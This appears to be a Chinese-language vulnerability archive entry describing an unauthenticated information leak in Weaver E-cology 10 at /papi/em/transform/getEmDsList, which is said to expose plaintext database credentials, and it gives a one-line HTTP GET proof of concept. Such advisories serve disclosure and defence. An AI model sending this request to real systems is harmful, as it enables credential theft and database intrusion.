---
title: 泛微E-cology 10 /papi/em/transform/getEmDsList 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: 泛微
product: 泛微Ecology
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/mai3RSkQ0dAAZb17yMSYPTBPasRnO6NV7Md0vEn7CJOBB0ALcfhB1e5Q-ZwJP8bp3jooiVFEj41lSwrKmMfgQKAsqhVJRLFBN03EIbdewugGHoNzTdRsHi_ME_uq4g
references:
- https://www.ddpoc.com/DVB-2026-10987.html
- https://cn-sec.com/archives/5131693.html
- https://stemcellsclinical.com/vulnerability?page=2
- https://blog.anhunsec.cn/sec/fx
---

# 泛微E-cology 10 /papi/em/transform/getEmDsList 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mai3RSkQ0dAAZb17yMSYPTBPasRnO6NV7Md0vEn7CJOBB0ALcfhB1e5Q-ZwJP8bp3jooiVFEj41lSwrKmMfgQKAsqhVJRLFBN03EIbdewugGHoNzTdRsHi_ME_uq4g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：泛微Ecology
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

泛微 E-cology10 系统中的 /papi/em/transform/getEmDsList 接口存在未授权敏感信息泄露漏洞，该接口未对访问者进行身份校验，攻击者可直接通过构造 GET 请求获取系统明文配置的数据库连接地址、账号、密码等核心敏感信息，利用难度极低，可进一步实现数据库远程登录、数据窃取、系统控制等高危攻击，属于高危漏洞。

## PoC

```http
GET /papi/em/transform/getEmDsList HTTP/1.1
```

独立文件：[`pocs/2026/2026_泛微e-cology-10-papi-em-transform-getemdslist-信息泄露漏洞.http`](../../pocs/2026/2026_泛微e-cology-10-papi-em-transform-getemdslist-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2026-10987.html
- https://cn-sec.com/archives/5131693.html
- https://stemcellsclinical.com/vulnerability?page=2
- https://blog.anhunsec.cn/sec/fx
